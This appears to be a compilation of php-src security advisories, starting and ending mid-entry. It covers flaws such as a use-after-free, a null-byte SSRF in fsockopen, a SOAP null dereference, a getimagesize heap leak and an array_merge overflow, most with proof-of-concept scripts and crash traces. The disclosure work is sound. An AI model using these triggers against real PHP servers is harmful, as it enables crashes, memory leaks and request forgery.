The `php_libxml_input_buffer_create_filename()` / `php_libxml_sniff_charset_from_stream()` function scans the header array from top to bottom, returning after finding the first `content-type` header. This `content-type` header does not necessarily belong to the response that corresponds to the HTML body that is being parsed.

### PoC

redirect.php
```
<?php

header('content-type: text/html;charset=utf-16');
header('location: http://example.com');
```

Run: `php -S localhost:8080` and then execute

```
<?php

// Or using DOMDocument / SimpleXML
$document = \Dom\HTMLDocument::createFromFile("http://localhost:8080/redirect.php");

if (\str_contains($document->querySelector('body')->textContent, 'Example')) {
  throw new Exception('Refusing to store example content');
}

var_dump(\str_contains($document->saveHtml(), 'Example')); // bool(true)
```

### Impact

This allows an attacker to cause a document to be parsed incorrectly, changing its meaning and possibly bypassing validation. When exporting such a document with `->saveHtml()` the document will be returned with the original charset.

Users that request documents via HTTP using the DOM or SimpleXML extensions are impacted.

## GHSA-wg4p-4hqh-c3g9 — Possible out of bounds read when XML_OPTION_SKIP_TAGSTART used
- CVE: None | Severity: low | CVSS: None `None` | CWE: 
- Published: 2025-03-13T17:44:29Z | URL: https://github.com/php/php-src/security/advisories/GHSA-wg4p-4hqh-c3g9
- Affected /: vulnerable < 8.1.32 patched 8.1.32
- Affected /: vulnerable < 8.2.28 patched 8.2.28
- Affected /: vulnerable < 8.3.18 patched 8.3.19
- Affected /: vulnerable < 8.4.5 patched 8.4.5
- Credits: ndossche

This is a reocurrence of bug #72714 .

### Impact

Out of bounds read can leak heap contents.

```php
<?php
$sample = "<?xml version=\"1.0\"?><test><child/></test>";
$parser = xml_parser_create();
xml_parser_set_option($parser, XML_OPTION_SKIP_TAGSTART, 100);
$res = xml_parse_into_struct($parser,$sample,$vals,$index);
var_dump($vals);
```

If we set `XML_OPTION_SKIP_TAGSTART` to a high value, we can read out of bounds.
It doesn't even have to be a crazy high value, as long as an attacker can supply XML with shorter tag names than expected they can trigger an OOB read.
I coincidentally came across this by reviewing `xml.c`, I noticed this is a reocurrence of https://bugs.php.net/bug.php?id=72714
This was originally fixed in https://github.com/php/php-src/commit/9164dc11e2323b8b80c389bb13d70789799b44fc, but it seems the fix was either incomplete or not merged properly.
Granted, this option is rarely used.

### Workarounds

Don't use `XML_OPTION_SKIP_TAGSTART`.


## GHSA-rwp7-7vc6-8477 — Reference counting in php_request_shutdown causes Use-After-Free
- CVE: CVE-2024-11235 | Severity: medium | CVSS: None `None` | CWE: CWE-416
- Published: 2025-03-13T17:44:39Z | URL: https://github.com/php/php-src/security/advisories/GHSA-rwp7-7vc6-8477
- Affected /: vulnerable < 8.3.18 patched 8.3.19
- Affected /: vulnerable < 8.4.5 patched 8.4.5
- Credits: junwha

### Summary

Exception handler frees variables via `cleanup_live_vars` for termination. However, the subsequent `php_request_shutdown` performs reference counting on these variables using `zend_gc_refcount`(read) and `zend_gc_delref`(write), resulting in use-after-free. Since `zend_mm_free_small` stores metadata in freed memory chunks, this use-after-free vulnerability may allows manipulation of the Zend allocator through reference count behaviors.

### Details

- **OS**: Ubuntu 22.04 (x86)
- **PHP Version**: php-8.4.0beta5
- **FYI**: A similar bug with the handler (#10169) was reported two years ago and patched, but it just increased the reference count before the handler.

```cpp
Access:
    #0 0x55d832ba169c in zend_gc_refcount Zend/zend_types.h:1318:12
    #1 0x55d832ba169c in zval_refcount_p Zend/zend_types.h:1367:9
    #2 0x55d832ba169c in zval_call_destructor Zend/zend_execute_API.c:217:35
    #3 0x55d832e53559 in zend_hash_reverse_apply Zend/zend_hash.c:2226:13
    #4 0x55d832ba1062 in shutdown_destructors Zend/zend_execute_API.c:262:4
    #5 0x55d832fd0b84 in zend_call_destructors Zend/zend.c:1325:3
    #6 0x55d8328338a7 in php_request_shutdown main/main.c:1916:3
    #7 0x55d832fdf066 in do_cli sapi/cli/php_cli.c:1105:3
    #8 0x55d832fdb393 in main sapi/cli/php_cli.c:1309:18
    #9 0x7f5f61429d8f in __libc_start_call_main csu/../sysdeps/nptl/libc_start_call_main.h:58:16
    #10 0x7f5f61429e3f in __libc_start_main csu/../csu/libc-start.c:392:3
    #11 0x55d832001ce4 in _start (sapi/cli/php+0x401ce4)

Free:
    #1 0x55d832a35696 in __zend_free Zend/zend_alloc.c:3308:2
    #2 0x55d832a38b0d in _efree Zend/zend_alloc.c:2747:3
    #3 0x55d832f3bfbf in zend_objects_store_del Zend/zend_objects_API.c:198:3
    #4 0x55d832fb603b in rc_dtor_func Zend/zend_variables.c:57:2
    #5 0x55d832bcdaee in cleanup_live_vars Zend/zend_execute.c
    #6 0x55d832e01cd5 in zend_dispatch_try_catch_finally_helper_SPEC Zend/zend_vm_execute.h:3227:2
    #7 0x55d832d5f83e in ZEND_HANDLE_EXCEPTION_SPEC_HANDLER Zend/zend_vm_execute.h
    #8 0x55d832bd2aa4 in execute_ex Zend/zend_vm_execute.h:58585:7
    #9 0x55d832bd362d in zend_execute Zend/zend_vm_execute.h:64237:2
    #10 0x55d832fd6a09 in zend_execute_script Zend/zend.c:1928:3
    #11 0x55d832839658 in php_execute_script_ex main/main.c:2578:13
    #12 0x55d832839c08 in php_execute_script main/main.c:2618:9
    #13 0x55d832fde33c in do_cli sapi/cli/php_cli.c:935:5
    #14 0x55d832fdb393 in main sapi/cli/php_cli.c:1309:18
    #15 0x7f5f61429d8f in __libc_start_call_main csu/../sysdeps/nptl/libc_start_call_main.h:58:16

Alloc:
    #1 0x55d832a390cc in __zend_malloc Zend/zend_alloc.c:3280:14
    #2 0x55d832a389ed in _emalloc Zend/zend_alloc.c:2737:10
    #3 0x55d832f3e1fc in zend_objects_new Zend/zend_objects.c:210:24
    #4 0x55d832a59ddb in _object_and_properties_init Zend/zend_API.c:1823:22
    #5 0x55d832a5a608 in object_init_ex Zend/zend_API.c:1846:9
    #6 0x55d832cb3990 in ZEND_NEW_SPEC_CONST_UNUSED_HANDLER Zend/zend_vm_execute.h:10895:6
    #7 0x55d832bd2aa4 in execute_ex Zend/zend_vm_execute.h:58585:7
    #8 0x55d832bd362d in zend_execute Zend/zend_vm_execute.h:64237:2
    #9 0x55d832fd6a09 in zend_execute_script Zend/zend.c:1928:3
    #10 0x55d832839658 in php_execute_script_ex main/main.c:2578:13
    #11 0x55d832839c08 in php_execute_script main/main.c:2618:9
    #12 0x55d832fde33c in do_cli sapi/cli/php_cli.c:935:5
    #13 0x55d832fdb393 in main sapi/cli/php_cli.c:1309:18
    #14 0x7f5f61429d8f in __libc_start_call_main csu/../sysdeps/nptl/libc_start_call_main.h:58:16
```

1. **free**: the object has a zero reference when the exception occurs, and it frees the object by `_efree`. `_efree` calls `zend_mm_free_small` internally, which writes the reference count-overlapping area to manage `zend_mm_free_slot` (Zend/zend_alloc.c:1434).  
2. **access**: after the exception is processed, the program requests `php_request_shutdown`, and starts to destroy the variables using destructors. In this step, PHP inspects the reference count to prevent double-free. However, the reference count is no longer valid, and it reads the part of the Zend metadata managed by `zend_mm_free_small`.
3. **undefined behavior*: After the first UAF, it subsequently accesses the variables and invoke `zend_gc_delref` as well. Thus, it manipulates the metadata of `zend_mm_free_small`.  Moreover, since the metadata contains typically larger value than the original reference count, the GC also lead to undefined behavior.   

### PoC
In PoC, `Foo` class has an `echo` for the non-defined constant `HI`, and `$foo->foo()->baz ??= 1` triggers this exception.

```php
<?php
class Foo {
    public function foo() {
        echo __METHOD__, "\n";
        return $this;
    }

    public function __set($name, $value) {
        echo HI, "\n";
        var_dump($value);
    }
}

$foo = new Foo();
$foo->foo()->baz ??= 1;
?>
```

Build command

```bash
./buildconf --force && \
./configure && \
make -j`nproc`
```

Run with

```cpp
./sapi/cli/php ./foo.php
```

### Impact

This is a heap use-after-free vulnerability. It occurs because reference counting is performed after live variables are destroyed by exception handlers, resulting in the manipulation of the metadata of Zend allocator. Any component that can create variables, trigger exceptions, and terminate with php_request_shutdown is affected (including PHP CLI and PHP-fuzz-execute).

To exploit this, an attacker would have to:

* Find an application with code similar to this
* Ensure that an exception is thrown in `__set` (it is unlikely that real code will have a statement that always throws here)
* Exploit the use-after-free

This is unlikely but possible.

### Version

This is present only in PHP 8.3+. The PHP 8.2 and versions before are not impacted.


## GHSA-3cr5-j632-f35r — Null byte termination in hostnames
- CVE: CVE-2025-1220 | Severity: low | CVSS: None `None` | CWE: CWE-918
- Published: 2025-07-03T12:27:07Z | URL: https://github.com/php/php-src/security/advisories/GHSA-3cr5-j632-f35r
- Affected /: vulnerable < 8.1.33 patched 8.1.33
- Affected /: vulnerable < 8.2.29 patched 8.2.29
- Affected /: vulnerable < 8.3.23 patched 8.3.23
- Affected /: vulnerable < 8.4.10 patched 8.4.10
- Credits: mdsnins

### Summary
`fsockopen()` doesn't regard `hostname` as well, `hostname` is terminated at the null byte. This can cause Server Side Request Forgery in general case.

### Details

During `fsockopen` is being called `hostname` is passed directly to the low-level C function calls.

[/etc/standard/fsock.c:50](https://github.com/php/php-src/blob/80637d11b39b26f32fc2fbf5150c9564dd30edd5/ext/standard/fsock.c#L50)
```c
static void php_fsockopen_stream(INTERNAL_FUNCTION_PARAMETERS, int persistent)
{
	char *host;
	size_t host_len;
	zend_long port = -1;
	zval *zerrno = NULL, *zerrstr = NULL;
	double timeout;
	bool timeout_is_null = 1;
#ifndef PHP_WIN32
	time_t conv;
#else
	long conv;
#endif
	struct timeval tv;
	char *hashkey = NULL;
	php_stream *stream = NULL;
	int err;
	char *hostname = NULL;
	size_t hostname_len;
	zend_string *errstr = NULL;

	ZEND_PARSE_PARAMETERS_START(1, 5)
		Z_PARAM_STRING(host, host_len)
		Z_PARAM_OPTIONAL
		Z_PARAM_LONG(port)
		Z_PARAM_ZVAL(zerrno)
		Z_PARAM_ZVAL(zerrstr)
		Z_PARAM_DOUBLE_OR_NULL(timeout, timeout_is_null)
	ZEND_PARSE_PARAMETERS_END();

// ...

	stream = php_stream_xport_create(hostname, hostname_len, REPORT_ERRORS,
			STREAM_XPORT_CLIENT | STREAM_XPORT_CONNECT, hashkey, &tv, NULL, &errstr, &err);

```

When `fsockopen()` is called, it retrieves hostname from first parameter, into `host` and `host_len`. `host` can contain null bytes in the middle of the string, but `host_len` can be used to prevent unexpected null termination. These two `host` and `host_len` is passed to `php_stream_xport_create()`


[/main/streams/transports.c:_php_stream_xporet_create()](https://github.com/php/php-src/blob/80637d11b39b26f32fc2fbf5150c9564dd30edd5/main/streams/transports.c#L97)

```c
	orig_path = name;
	for (p = name; isalnum((int)*p) || *p == '+' || *p == '-' || *p == '.'; p++) {
		n++;
	}

	if ((*p == ':') && (n > 1) && !strncmp("://", p, 3)) {
		protocol = name;
		name = p + 3;
		namelen -= n + 3;
	} else {
		protocol = "tcp";
		n = 3;
	}
```

After TCP factory is selected, `php_network_getaddresses()` is called, but still null bytes or any control characters are not processed. This will lead Server Side Request Forgery.

While other url-related functions like [parse_url](https://github.com/php/php-src/blob/80637d11b39b26f32fc2fbf5150c9564dd30edd5/ext/standard/url.c#L319) has processing logic using `zend_string` type and `iscntrl()` check. This difference can be used to trigger SSRF in general case.

For example, one developer can write following reasonable code.

```php
<?php

$connect_host = "(user_given_host):(user_given_port)";

$host = parse_url($connect_host, PHP_URL_HOST);
if(!str_ends_with($host, ".safedomain.com"))
  die("Wrong host");

$fp = fsockopen($connect_host);

...
```

When `$connect_host` is given as `localhost\0.safedomain.com`, `parse_url` will return `localhost_.safedomain.com` as its host, which can pass the security check, but `fsockopen()` will connect to `localhost` and occurs server side request forgery.

### PoC
```php
<?php

$fp = fsockopen("localhost\0.some-domain-for-me.com, 4000);
fwrite($fp, "TEST\n");
fclose($fp);
```

This code will connect to `localhost:4000`.

### Impact

Server Side Request Forgery

### Classification

PHP does not usually classify `\0` as a security issue because users are expected to sanitize the input. Nevertheless this was considered as a low impact security issue as a precaution for users that do not do that. It also take into account that the patch is simple.


## GHSA-453j-q27h-5p8x — NULL Pointer Dereference in PHP SOAP Extension via Large XML Namespace Prefix
- CVE: CVE-2025-6491 | Severity: medium | CVSS: 5.9 `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:N/I:N/A:H` | CWE: CWE-476
- Published: 2025-07-03T12:27:21Z | URL: https://github.com/php/php-src/security/advisories/GHSA-453j-q27h-5p8x
- Affected /: vulnerable < 8.1.33 patched 8.1.33
- Affected /: vulnerable < 8.2.29 patched 8.2.29
- Affected /: vulnerable < 8.3.23 patched 8.3.23
- Affected /: vulnerable < 8.4.10 patched 8.4.10
- Credits: Lekssays

### Summary

If a SoapVar instance is created with a fully qualified name larger than 2G, this will cause a NULL pointer dereference resulting in a segmentation fault, leading to a denial of service.

**Product**: PHP <= 8.5.0-dev with libxml2 < 2.13

**Discovered by**: Ahmed Lekssays ([Qatar Computing Research Institute](https://cs.qcri.org)).

### Details
Libxml versions prior to 2.13 cannot correctly handle a call to xmlNodeSetName() with a name longer than 2G. It will leave the node object in an invalid state with a NULL name. This later causes a NULL pointer dereference when using the name during message serialization.

This can be exploited if a SoapVar is created with a fully qualified name that is longer than 2G. This would be possible if some application code uses a namespace prefix from an untrusted source like from a remote SOAP service.

### PoC
Create a PHP file with the following content:

```php
<?php
ini_set('memory_limit', '6144M');
// 2 GB prefix to overflow int (INT_MAX = 2147483647)
$hugePrefix = str_repeat("A", 0x7fffffff);
// This is the local part of the XML name
$localName = "Element";
// This will be passed to xmlBuildQName(prefix: hugePrefix, ncname: localName)
$soapVar = new SoapVar(
    "value",
    XSD_STRING,
    null,
    null,
    "{$hugePrefix}:{$localName}" // Triggers xmlBuildQName
);
$options = [
    'location' => 'http://127.0.0.1/', // localhost dummy
    'uri' => 'urn:dummy',
    'trace' => 1,
    'exceptions' => true,
];
try {
    $client = new SoapClient(null, $options);
    $client->__soapCall("DummyFunction", [$soapVar]);
} catch (Exception $e) {
    echo "Caught Exception: " . $e->getMessage() . "\n";
}
?>
```

Run with: `php poc.php`

The script will immediately crash with a segmentation fault. GDB shows the crash occurs in strcmp() with a null pointer dereference. Valgrind confirms "Invalid read of size 1 at address 0x0".

### Impact
This is a null pointer dereference vulnerability (CWE-476) that affects any PHP installation with the SOAP extension enabled. The vulnerability can be triggered when a SoapVar is created with a qualified name based on user-controlled SOAP data.

Impact includes:
- Denial of Service: Reliable crash causing PHP process termination
- Service disruption: Affects web applications using SOAP functionality

### GDB Trace
```
GNU gdb (Ubuntu 16.2-8ubuntu1) 16.2
Reading symbols from /usr/local/bin/php...
(gdb) b xmlBuildQName
Breakpoint 1 at 0x14b440
(gdb) run
Starting program: /usr/local/bin/php poc.php
[Thread debugging using libthread_db enabled]
Using host libthread_db library "/lib/aarch64-linux-gnu/libthread_db.so.1".

Program received signal SIGSEGV, Segmentation fault.
__GI_strcmp () at ../sysdeps/aarch64/strcmp.S:78

(gdb) bt
#0  __GI_strcmp () at ../sysdeps/aarch64/strcmp.S:78
#1  0x0000aaaaaaf8e72c in serialize_zval (val=0xfffff76010f0, param=0x0, paramName=0xffffffffc738 "param0", style=1, parent=0xaaaaac484090) at /php-src/ext/soap/soap.c:4175
#2  0x0000aaaaaaf8e55c in serialize_parameter (param=0x0, param_val=0xfffff76010f0, index=0, name=0x0, style=1, parent=0xaaaaac484090) at /php-src/ext/soap/soap.c:4144
#3  0x0000aaaaaaf8ddc8 in serialize_function_call (this_ptr=0xfffff7614220, function=0x0, function_name=0xfffff765f6a8 "DummyFunction", uri=0xfffff765f798 "urn:dummy", arguments=0xfffff76010f0, arg_count=1, version=1, soap_headers=0x0) at /php-src/ext/soap/soap.c:4005
#4  0x0000aaaaaaf87794 in do_soap_call (execute_data=0xfffff7614200, this_ptr=0xfffff7614220, function=0xfffff765f690, arg_count=1, real_args=0xfffff76010f0, return_value=0xffffffffcfb8, location=0xfffff765f730, soap_action=0x0, call_uri=0xfffff765f780, soap_headers=0x0, output_headers=0x0) at /php-src/ext/soap/soap.c:2421
#5  0x0000aaaaaaf88164 in soap_client_call_common (this_ptr=0xfffff7614220, function=0xfffff765f690, args=0xfffff7659480, location=0x0, soap_action=0x0, uri=0x0, soap_headers=0x0, free_soap_headers=false, output_headers=0x0, execute_data=0xfffff7614200, return_value=0xffffffffcfb8) at /php-src/ext/soap/soap.c:2559
#6  0x0000aaaaaaf88664 in zim_SoapClient___soapCall (execute_data=0xfffff7614200, return_value=0xffffffffcfb8) at /php-src/ext/soap/soap.c:2651
#7  0x0000aaaaab286f9c in ZEND_DO_FCALL_SPEC_RETVAL_UNUSED_HANDLER () at /php-src/Zend/zend_vm_execute.h:1992
#8  0x0000aaaaab317060 in execute_ex (ex=0xfffff7614020) at /php-src/Zend/zend_vm_execute.h:58962
#9  0x0000aaaaab31b918 in zend_execute (op_array=0xfffff7684000, return_value=0x0) at /php-src/Zend/zend_vm_execute.h:64385
#10 0x0000aaaaab3d23c0 in zend_execute_script (type=8, retval=0x0, file_handle=0xffffffffe840) at /php-src/Zend/zend.c:1943
#11 0x0000aaaaab13bea4 in php_execute_script_ex (primary_file=0xffffffffe840, retval=0x0) at /php-src/main/main.c:2594
#12 0x0000aaaaab13c030 in php_execute_script (primary_file=0xffffffffe840) at /php-src/main/main.c:2634
#13 0x0000aaaaab3d4c68 in do_cli (argc=2, argv=0xaaaaac2e5470) at /php-src/sapi/cli/php_cli.c:952
#14 0x0000aaaaab3d5bf8 in main (argc=2, argv=0xaaaaac2e5470) at /php-src/sapi/cli/php_cli.c:1363
```

### Valgrind Trace
```
valgrind php poc.php
==23007== Memcheck, a memory error detector
==23007== Copyright (C) 2002-2024, and GNU GPL'd, by Julian Seward et al.
==23007== Using Valgrind-3.24.0 and LibVEX; rerun with -h for copyright info
==23007== Command: php poc.php
==23007== 
==23007== Warning: set address range perms: large range [0x59c8b000, 0xd9c8c000) (defined)
==23007== Warning: set address range perms: large range [0x59c8b000, 0xd9c8c000) (noaccess)
==23007== Warning: set address range perms: large range [0x59c8b000, 0xd9e8b000) (defined)
==23007== Warning: set address range perms: large range [0xd9e01000, 0x159e02000) (defined)
==23007== Warning: set address range perms: large range [0xd9e01000, 0x159e02000) (noaccess)
==23007== Warning: set address range perms: large range [0xd9e01000, 0x15a001000) (defined)
==23007== Invalid read of size 1
==23007==    at 0x488FE8C: strcmp (in /usr/libexec/valgrind/vgpreload_memcheck-arm64-linux.so)
==23007==    by 0x5F672B: serialize_zval (soap.c:4175)
==23007==    by 0x5F655B: serialize_parameter (soap.c:4144)
==23007==    by 0x5F5DC7: serialize_function_call (soap.c:4005)
==23007==    by 0x5EF793: do_soap_call (soap.c:2421)
==23007==    by 0x5F0163: soap_client_call_common (soap.c:2559)
==23007==    by 0x5F0663: zim_SoapClient___soapCall (soap.c:2651)
==23007==    by 0x8EEF9B: ZEND_DO_FCALL_SPEC_RETVAL_UNUSED_HANDLER (zend_vm_execute.h:1992)
==23007==    by 0x97F05F: execute_ex (zend_vm_execute.h:58962)
==23007==    by 0x983917: zend_execute (zend_vm_execute.h:64385)
==23007==    by 0xA3A3BF: zend_execute_script (zend.c:1943)
==23007==    by 0x7A3EA3: php_execute_script_ex (main.c:2594)
==23007==  Address 0x0 is not stack'd, malloc'd or (recently) free'd
==23007== 
==23007== 
==23007== Process terminating with default action of signal 11 (SIGSEGV)
==23007==  Access not within mapped region at address 0x0
==23007==    at 0x488FE8C: strcmp (in /usr/libexec/valgrind/vgpreload_memcheck-arm64-linux.so)
==23007==    by 0x5F672B: serialize_zval (soap.c:4175)
==23007==    by 0x5F655B: serialize_parameter (soap.c:4144)
==23007==    by 0x5F5DC7: serialize_function_call (soap.c:4005)
==23007==    by 0x5EF793: do_soap_call (soap.c:2421)
==23007==    by 0x5F0163: soap_client_call_common (soap.c:2559)
==23007==    by 0x5F0663: zim_SoapClient___soapCall (soap.c:2651)
==23007==    by 0x8EEF9B: ZEND_DO_FCALL_SPEC_RETVAL_UNUSED_HANDLER (zend_vm_execute.h:1992)
==23007==    by 0x97F05F: execute_ex (zend_vm_execute.h:58962)
==23007==    by 0x983917: zend_execute (zend_vm_execute.h:64385)
==23007==    by 0xA3A3BF: zend_execute_script (zend.c:1943)
==23007==    by 0x7A3EA3: php_execute_script_ex (main.c:2594)
==23007==  Address 0x0 is not stack'd, malloc'd or (recently) free'd
==23007== 
==23007== HEAP SUMMARY:
==23007==     in use at exit: 2,512,339 bytes in 16,376 blocks
==23007==   total heap usage: 17,710 allocs, 1,334 frees, 3,078,295 bytes allocated
==23007== 
==23007== LEAK SUMMARY:
==23007==    definitely lost: 27,168 bytes in 849 blocks
==23007==    indirectly lost: 40 bytes in 1 blocks
==23007==      possibly lost: 2,040,256 bytes in 13,322 blocks
==23007==    still reachable: 444,875 bytes in 2,204 blocks
==23007==         suppressed: 0 bytes in 0 blocks
==23007== 
==23007== ERROR SUMMARY: 1 errors from 1 contexts (suppressed: 0 from 0)
Segmentation fault
```

## GHSA-hrwm-9436-5mv3 — pgsql extension does not check for errors during escaping
- CVE: CVE-2025-1735 | Severity: medium | CVSS: None `None` | CWE: 
- Published: 2025-07-03T12:27:50Z | URL: https://github.com/php/php-src/security/advisories/GHSA-hrwm-9436-5mv3
- Affected /: vulnerable < 8.1.33 patched 8.1.33
- Affected /: vulnerable < 8.2.29 patched 8.2.29
- Affected /: vulnerable < 8.3.23 patched 8.3.23
- Affected /: vulnerable < 8.4.10 patched 8.4.10

### Summary

Missing error checking could result in SQL injection and missing error handling could lead to crashes due to null pointer dereferences.

### Details

This is related to https://www.postgresql.org/support/security/CVE-2025-1094/ that was reported to postgres.  The reporter used php to showcase the problem.

While working on addressing the report, it was realised that PHP uses the escape functions in a way that does not allow for errors to be reported. Specifically the error parameters is not passed to PQescapeStringConn(), which therefore cannot report an error.

While postgres now tries to make sure that the escaped string will trigger errors on the server-side if the string is invalidly encoded, that still can be insufficient, depending on how the escaped values are used.

It was also noted that several calls to PQescapeIdentifier() do not check for the returned value being NULL, despite that being the documented way that PQescapeIdentifier() (and PQescapeLiteral()) to report errors.  Seems like that could cause crashes or at least UB in some of the callsites.

## GHSA-3237-qqm7-mfv7 — Information Leak of Memory in getimagesize
- CVE: CVE-2025-14177 | Severity: medium | CVSS: None `None` | CWE: CWE-524
- Published: 2025-12-18T16:10:22Z | URL: https://github.com/php/php-src/security/advisories/GHSA-3237-qqm7-mfv7
- Affected /: vulnerable < 8.1.34 patched 8.1.34
- Affected /: vulnerable < 8.2.30 patched 8.2.30
- Affected /: vulnerable < 8.3.29 patched 8.3.29
- Affected /: vulnerable < 8.4.16 patched 8.4.16
- Affected /: vulnerable < 8.5.1 patched 8.5.1

# Information Leak of Memory
Product: PHP EXT/STANDARD
Version: 8.6.0
CWE-ID:
•	[CWE-524: Use of Cache Containing Sensitive Information](https://cwe.mitre.org/data/definitions/524.html)
•	[CAPEC-204: Lifting Sensitive Data Embedded in Cache](https://capec.mitre.org/data/definitions/204.html)
CVSS vector v.4.0: 6.3 (AV:N/AC:L/AT:P/PR:N/UI:N/VC:L/VI:N/VA:N/SC:N/SI:N/SA:N)
Description: The application insufficiently controls access to information processed by the application data caching tool. As a result, an attacker can gain access to cached data.
Mitigation: Restrict access to information processed by the application data caching tool. Additionally, avoid caching information when unnecessary and, where possible, ensure cache encryption.

**Researcher: Nikita Sveshnikov (Positive Technologies)**

## Research 
Researcher discovered zero-day vulnerability «Information Leak of Memory» in PHP EXT/STANDARD.
This report includes a minimal proof‑of‑concept that demonstrates a bug in php-src/ext/standard/image.c where APPn data read for getimagesize(..., $info) may be corrupted and contain uninitialized heap bytes.
poc.php is a minimal Proof of Concept (Listing 1). Writes a small JPEG (min.jpg), reads it through php://filter to force multi‑chunk reads and prints a human‑readable verdict with an inline leak marker snippet when found.

### Vulnerability reproduction 

The steps below outline the vulnerability reproduction.
•	Use the last PHP cli: ./php8.5.1 poc.php
•	Output shows:
    - Expected/actual APP1 length
    - Expected vs returned APP1 head (hex)
    - Result: VULNERABLE … or Result: OK …
    - If vulnerable: Leak marker found: offset=… and a short ASCII/HEX snippet with the marker highlighted in [].
Note, the issue triggers under multi‑chunk reads. Reading directly from file or from a string often returns in one read and may not reproduce. The PoC uses php://filter/... specifically to ensure chunked reading.

### Vulnerability analysis

php_read_stream_all_chunks() writes every chunk into the start of the buffer without advancing the destination pointer. The function then reports success as if the full buffer were filled, so the tail may contain uninitialized memory and the head is overwritten by the last chunk. That buffer is stored into $info['APPn'].

Listing 1. PoC Source Code

```
<?php
// Minimal PoC: corruption/uninitialized memory leak when reading APP1 via php://filter

$file = __DIR__ . '/min.jpg';

// Make APP1 large enough so it is read in multiple chunks
$chunk = 8192;
$tail  = 123;
$payload = str_repeat('A', $chunk) . str_repeat('B', $chunk) . str_repeat('Z', $tail);
$app1Len = 2 + strlen($payload);

// Minimal JPEG: SOI + APP1 + SOF0(1x1) + EOI
$sof  = "\xFF\xC0" . pack('n', 11) . "\x08" . pack('n',1) . pack('n',1) . "\x01\x11\x00";
$jpeg = "\xFF\xD8" . "\xFF\xE1" . pack('n', $app1Len) . $payload . $sof . "\xFF\xD9";
file_put_contents($file, $jpeg);

// Mini heap-spray: fill heap with a marker and free it, so the C buffer
// can reuse those areas and return marker remnants in $info['APP1']
$marker = 'LEAK-MARKER-123!';
$spr = substr(str_repeat($marker, intdiv(strlen($payload) + strlen($marker) - 1, strlen($marker))), 0, strlen($payload));
$spray = [];
for ($i = 0; $i < 512; $i++) {
    $x = $spr; $x[0] = chr($i & 0x7F); // COW -> distinct allocations
    $spray[$i] = $x;
}
unset($spray, $x);
gc_collect_cycles();

// Read through a filter to enforce multiple reads
$src = 'php://filter/read=string.rot13|string.rot13/resource=' . $file;
$info = null;
if (!@getimagesize($src, $info) || !isset($info['APP1'])) {
    echo "Error: failed to obtain APP1 from getimagesize().\n";
    exit(1);
}

$exp = $payload;
$ret = $info['APP1'];

// Human-readable output
$lenExp = strlen($exp);
$lenRet = strlen($ret);
echo "APP1 length: expected=$lenExp, actual=$lenRet\n";
echo "Expected APP1 head (HEX): ", bin2hex(substr($exp, 0, 16)), "\n";
echo "Returned APP1 head (HEX): ", bin2hex(substr($ret, 0, 16)), "\n";
echo ($exp === $ret)
    ? "Result: OK — data matches.\n"
    : "Result: VULNERABLE — data differs (corruption/leak).\n";

// If found — show marker offset and a short snippet
$pos = strpos($ret, $marker);

if ($pos !== false) {
    echo "Leak marker found: offset=$pos (inside returned APP1).\n";
    $ctx = 12; // bytes of context left/right
    $start = max(0, $pos - $ctx);
    $end = min(strlen($ret), $pos + strlen($marker) + $ctx);
    $before = substr($ret, $start, $pos - $start);
    $mid    = substr($ret, $pos, strlen($marker));
    $after  = substr($ret, $pos + strlen($marker), $end - ($pos + strlen($marker)));

    $sanitize = function ($s) {
        return preg_replace('/[^\x20-\x7E]/', '.', $s);
    };
    $asciiLine = $sanitize($before) . '[' . $mid . ']' . $sanitize($after);
    $hexLine = bin2hex($before) . '[' . bin2hex($mid) . ']' . bin2hex($after);

    echo "Snippet with marker (ASCII, marker in []): ", $asciiLine, "\n";
    echo "Snippet with marker (HEX, marker in []):   ", $hexLine, "\n";
} else if ($exp !== $ret) {
    echo "Marker not found, but data differs — still indicates a read bug.\n";
}
 ```
<img width="975" height="154" alt="image" src="https://github.com/user-attachments/assets/8efe3463-2581-42b9-a59a-96faa6bb9f21" />
Figure 1.

## Security impact

This issue was originally not classified as a security issue due to usage of stream filter in recreation of the issue and the fact that only realy image file is supposed to be used. However, after deeper investigation during the fix, it was discovered that this can be exploitable if attacker knows the stream chunk size (which is mostly default) even on normal image. Such attack would be more complex but possible.

## GHSA-h96m-rvf9-jgm2 — Heap buffer overflow in array_merge()
- CVE: CVE-2025-14178 | Severity: medium | CVSS: 6.5 `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:N/I:L/A:H` | CWE: 
- Published: 2025-12-18T16:10:32Z | URL: https://github.com/php/php-src/security/advisories/GHSA-h96m-rvf9-jgm2
- Affected /: vulnerable < 8.1.34 patched 8.1.34
- Affected /: vulnerable < 8.2.30 patched 8.2.30
- Affected /: vulnerable < 8.3.29 patched 8.3.29
- Affected /: vulnerable < 8.4.16 patched 8.4.16
- Affected /: vulnerable < 8.5.1 patched 8.5.1
- Credits: ndossche

The following PHP code triggers a reliable heap buffer overflow:
```php
$arr = range(0, 2**29);
array_merge($arr, $arr, $arr, $arr, $arr, $arr, $arr, $arr);
```

Or the general case:
```php
$power = 24; // You can choose this number 1 <= $power < 32
$arr = range(0, 2**$power);
array_merge(...array_fill(0, 2**(32-$power), $arr));
```

This is because packed arrays in array_merge() have an optimization that requires precomputing the count of the elements, done using `count += zend_hash_num_elements(Z_ARRVAL_P(arg));`. However, this may overflow. Note that even if it didn't, it would cause a DoS because array_init() will trigger a bailout with too large counts.

The code provided is artificial, but I believe this can happen in the real world with for example large sets of JSON data that are then passed to array_merge(). The total count just has to exceed HT_MAX_SIZE to trigger the DoS or the 32-bit limit to trigger the buffer overflow.

### Impact

If we were using a memory safe language we would "just" be limited to the DoS, but now we have heap corruption and all the joys of it.
This bug has been in PHP since PHP 7.1.

### Workarounds
Prevent a large number of inputs of long arrays to array_merge().

### Security impact

As noted the example code is just a PoC exploit trigger.

The JSON file could be crafted and loaded via json_decode that results in a structure like: [array1, array2, array3, ...]. Then the code could use `array_merge(array1, array2, array3, ...)` from the JSON data. The arrays itself may be relatively small but if the sum of elements exceed the HT_MAX_SIZE bound, the buffer overflow is triggered.

Something like this:

```php
<?php
$array = json_decode(file_get_contents('input.json')); // array of arrays
array_merge(...$array);
```

## GHSA-8xr5-qppj-gvwj — NULL Pointer Dereference in PDO quoting
- CVE: CVE-2025-14180 | Severity: medium | CVSS: None `None` | CWE: CWE-476
- Published: 2025-12-18T16:10:58Z | URL: https://github.com/php/php-src/security/advisories/GHSA-8xr5-qppj-gvwj
- Affected /: vulnerable < 8.1.34 patched 8.1.34
- Affected /: vulnerable < 8.2.30 patched 8.2.30
